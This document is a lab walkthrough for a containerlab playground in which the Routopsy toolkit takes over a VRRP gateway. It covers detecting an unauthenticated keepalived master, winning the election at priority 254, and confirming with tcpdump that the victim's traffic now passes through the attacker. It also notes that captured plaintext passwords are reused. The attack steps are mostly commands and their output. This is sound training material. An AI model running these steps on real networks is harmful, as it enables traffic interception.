# VRRP gateway-takeover walkthrough

A keepalived master owns the virtual IP (gateway) `10.70.70.100` for VRRP group
51 on host bridge `clabvrrp`, with **no authentication** and **priority 150**.
A victim defaults through that VIP. Routopsy takes the gateway over by bringing
up its own keepalived at the maximum priority (254).

## Deploy

```bash
cd playground/containerlab/vrrp
./deploy.sh
```

Confirm the master is advertising:

```bash
sudo tcpdump -ni clabvrrp vrrp -c 2
#   10.70.70.2 > 224.0.0.18: VRRPv2, Advertisement, vrid 51, prio 150, authtype none
```

## Scan

```bash
cd ../../../routopsy-toolkit
sudo .venv/bin/python main.py --interface clabvrrp --protocol vrrp --scan --count 5
#   [+]Detected a vulnerable VRRP configuration for 10.70.70.2
```

(`authtype none` and `priority < 254` is what makes it attackable.)

## Attack — take over the gateway

```bash
sudo .venv/bin/python main.py --interface clabvrrp --protocol vrrp --attack --target 10.70.70.2 --count 5
```

Routopsy generates a keepalived config with priority 254 and starts the
`routopsy-vrrp-attacker` container. It wins the election, so the VIP (the
victim's gateway) is now the attacker:

```bash
sudo tcpdump -ni clabvrrp vrrp -c 2
#   10.70.70.254 > 224.0.0.18: VRRPv2, Advertisement, vrid 51, prio 254, authtype none
```

The adverts now come from `10.70.70.254` (the attacker) at priority 254 — it
owns the gateway, and the victim's egress traffic flows through it.

## Clean up

```bash
sudo .venv/bin/python main.py --interface clabvrrp --protocol vrrp --clean --target 10.70.70.2
cd ../playground/containerlab/vrrp && ./destroy.sh
```

## Note

If the master used `authtype 1` (plaintext), Routopsy reuses the password it
captured; `authtype 2` (IP auth header) is not attackable with this method.
